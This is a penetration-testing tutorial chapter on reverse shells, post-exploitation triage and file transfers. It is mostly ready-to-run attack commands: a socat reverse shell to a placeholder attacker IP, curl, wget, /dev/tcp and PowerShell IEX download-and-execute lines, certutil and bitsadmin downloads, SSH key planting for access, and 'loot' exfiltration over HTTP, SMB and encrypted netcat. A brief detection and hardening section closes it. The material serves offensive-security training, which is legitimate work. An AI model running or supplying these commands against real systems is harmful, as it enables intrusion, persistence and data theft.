---
title: "Shells, Post-Exploitation Triage & Universal File Transfers"
description: "How reverse/bind shells and PTYs work internally, fast Linux/Windows triage commands, complete file-transfer syntax (HTTP, HTTPS, SMB, Bash /dev/tcp, PowerShell, LOLBins, OpenSSL), detection, and hardening."
chapter: 4
phase: "Initial Access & Transfer"
difficulty: "foundational"
order: 4
tags: ["shells", "file-transfer", "lolbins", "post-exploitation", "linux", "windows"]
relatedLinks:
  - label: "Metasploit & Meterpreter Post-Exploitation"
    href: "/blog/metasploit-post-exploitation/"
  - label: "DevHub — HTB Walkthrough"
    href: "/labs/devhub/"
---

## 1. Shell Internals & PTY Stabilization

A raw reverse shell created with `nc` or `bash -i` redirects `stdin`, `stdout`, and `stderr` over a TCP socket without allocating a **pseudo-terminal (PTY)**. Without a PTY pair (master/slave device under `/dev/pts/`), interactive programs (`su`, `sudo`, `ssh`, `vim`) refuse to read passwords or render properly, and pressing `Ctrl+C` sends `SIGINT` to *your local netcat listener* instead of the remote command—killing the shell.

### Full Interactive Linux PTY Upgrade

```bash
# Step 1 (target): spawn a PTY-backed shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Alternative when python3 is absent:
script -qc /bin/bash /dev/null

# Step 2 (local): background the listener with Ctrl+Z
# Put local terminal in raw mode (disables local echo & signal handling) and foreground
stty raw -echo; fg

# Step 3 (target): press Enter twice, set TERM and terminal dimensions
export TERM=xterm-256color
stty rows 40 cols 140
```

**Checking your own local dimensions before Step 3:** `stty size` (prints `rows cols`).

### Upgraded Listener Alternatives (`socat` & `rlwrap`)

```bash
# rlwrap adds arrow-key history & line editing to plain netcat (especially useful for Windows shells)
rlwrap -cAr nc -lvnp 4444

# Full TTY reverse shell with socat (no manual stty upgrade required!)
# Attacker:
socat file:`tty`,raw,echo=0 tcp-listen:4444
# Target:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<ATTACKER_IP>:4444
```

### Temporary SSH Key Access (Authorized Labs)

When `22/tcp` is open and authorized, adding an operator `ed25519` key provides encrypted transit, file transfer (`scp`/`sftp`), and native port forwarding:

```bash
# Attacker
ssh-keygen -t ed25519 -f ~/.ssh/op_ed25519 -N ""
cat ~/.ssh/op_ed25519.pub

# Target
mkdir -p ~/.ssh && chmod 700 ~/.ssh
echo '<PUBLIC_KEY>' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
```

> **OPSEC:** Remove any temporary keys or staged tools during engagement teardown and record all artifacts created.

---

## 2. First 60 Seconds: Native Situational Awareness

Run fast built-in commands **before** dropping automated scanners (`LinPEAS`/`WinPEAS`) to understand your identity, privileges, OS build, and network position without generating unnecessary telemetry.

| Goal | Linux | Windows (`cmd` / `powershell`) |
|---|---|---|
| **Identity & groups** | `id; whoami; groups` | `whoami /all` |
| **OS & kernel build** | `uname -a; cat /etc/os-release` | `systeminfo \| findstr /B /C:"OS Name" /C:"OS Version"` |
| **Interfaces & routes** | `ip a; ip route; ss -lntp` | `ipconfig /all; route print; netstat -ano` |
| **Processes & cmdlines** | `ps auxf` | `tasklist /v` or `Get-CimInstance Win32_Process \| select Name,ProcessId,CommandLine` |
| **Domain / AD context** | `realm list; cat /etc/krb5.conf` | `echo %USERDNSDOMAIN%; nltest /dsgetdc:%USERDNSDOMAIN%` |
| **Immediate priv hints** | `sudo -l 2>/dev/null; find / -perm -4000 2>/dev/null` | `whoami /priv; whoami /groups` |
| **Defensive posture** | `which auditd; ls /etc/apparmor.d 2>/dev/null` | `sc query WinDefend; Get-MpComputerStatus` |

---

## 3. Universal File Transfers (Linux & Windows)

Always select the transfer mechanism that matches **allowed egress protocols** and **monitoring sensitivity**.

### Attacker-Side Staging Servers

```bash
# Plain HTTP server (Python 3)
python3 -m http.server 8000

# Encrypted HTTPS server (self-signed TLS cert)
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 1 -nodes -subj "/CN=cdn"
python3 -c "import http.server,ssl; s=http.server.HTTPServer(('0.0.0.0',443),http.server.SimpleHTTPRequestHandler); c=ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); c.load_cert_chain('cert.pem','key.pem'); s.socket=c.wrap_socket(s.socket,server_side=True); s.serve_forever()"

# Authenticated SMBv2 server (Impacket — ideal for Windows copy/UNC)
impacket-smbserver share . -smb2support -user op -password 'StrongPass!123'

# HTTP upload receiver (accepts POST/PUT uploads from targets)
python3 -m uploadserver 8001
```

### Linux Target Downloads

```bash
# curl / wget (HTTP or HTTPS)
curl -fsSL http://<ATTACKER_IP>:8000/linpeas.sh -o /tmp/lp.sh
wget -q http://<ATTACKER_IP>:8000/linpeas.sh -O /tmp/lp.sh

# Pure Bash /dev/tcp (works when curl, wget, and python are all missing)
exec 3<>/dev/tcp/<ATTACKER_IP>/8000
echo -e "GET /tool HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n" >&3
cat <&3 > /tmp/tool

# Base64 copy-paste (air-gapped interactive shell)
# Attacker: base64 -w 0 tool
echo '<BASE64>' | base64 -d > /tmp/tool && chmod +x /tmp/tool
```

### Windows Target Downloads & LOLBins

| Method | Exact Command | Notes / Telemetry |
|---|---|---|
| **PowerShell (disk)** | `iwr -Uri http://<IP>:8000/t.exe -OutFile C:\Temp\t.exe` | Works in PS 3+; check CLM/AMSI |
| **PowerShell (memory)** | `IEX (New-Object Net.WebClient).DownloadString('http://<IP>:8000/s.ps1')` | Avoids disk drop; inspected by AMSI |
| **curl.exe** | `curl.exe -s http://<IP>:8000/t.exe -o C:\Temp\t.exe` | Native in Windows 10 1803+ & Server 2019+ |
| **certutil.exe** | `certutil.exe -urlcache -split -f http://<IP>:8000/t.exe C:\Temp\t.exe` | Classic LOLBin; **heavily alerted** |
| **bitsadmin.exe** | `bitsadmin /transfer job /download /priority high http://<IP>:8000/t.exe C:\Temp\t.exe` | Logged in BITS-Client Operational log |
| **SMB copy** | `copy \\<IP>\share\t.exe C:\Temp\t.exe` | Requires TCP `445` egress |
| **Auth SMB mount** | `net use Z: \\<IP>\share /user:op StrongPass!123` | Works when anonymous SMB is blocked |

### Exfiltrating Loot Back to Operator

```powershell
# PowerShell HTTP POST upload
Invoke-RestMethod -Uri http://<ATTACKER_IP>:8001/upload -Method Post -InFile C:\Temp\loot.zip

# Direct SMB copy
copy C:\Temp\loot.zip \\<ATTACKER_IP>\share\loot.zip
```

```bash
# Encrypted archive transfer with OpenSSL + netcat
# Attacker (receiver)
nc -lvnp 9001 | openssl enc -d -aes-256-cbc -pbkdf2 -k 'OpSecret!' -out loot.tar.gz
# Target (sender)
tar czf - /path/to/loot | openssl enc -e -aes-256-cbc -pbkdf2 -k 'OpSecret!' | nc <ATTACKER_IP> 9001
```

---

## 4. Living Off The Land (LOLBins / GTFOBins)

Native signed OS binaries reduce disk-drop artifacts, though modern EDRs aggressively monitor abnormal **parent-child lineages** and **command-line flags**:

- **Windows:** `rundll32.exe`, `regsvr32.exe`, `mshta.exe`, `msbuild.exe`, `installutil.exe`, `certutil.exe`, `forfiles.exe`, `powershell.exe` ([LOLBAS](https://lolbas-project.github.io/)).
- **Linux:** `find`, `tar`, `python3`, `perl`, `awk`, `socat`, `openssl` ([GTFOBins](https://gtfobins.github.io/)).

> **Warning:** Using `certutil.exe -urlcache` or `powershell -enc` triggers immediate high-confidence SIEM/EDR alerts in most enterprise environments.

---

## 5. Defensive Detection & Hardening

- **Sysmon Event ID `1`:** Alert on `certutil`, `bitsadmin`, `mshta`, `curl`, and `powershell` spawned with outbound URL flags or encoded commands (`-enc`/`-e`).
- **Sysmon Event ID `11`:** Monitor executable/script creation inside staging directories (`C:\Users\Public`, `C:\Windows\Temp`, `/tmp`, `/dev/shm`).
- **Network Egress:** Block outbound TCP `445` at perimeter firewalls to prevent SMB exfiltration and accidental Net-NTLMv2 coercion.

---

## References

- LOLBAS Project — [Living Off The Land Binaries, Scripts and Libraries](https://lolbas-project.github.io/)
- GTFOBins — [Unix Binaries Security Bypass Catalog](https://gtfobins.github.io/)
- MITRE ATT&CK — [T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) & [T1059: Command and Scripting Interpreter](https://attack.mitre.org/techniques/T1059/)
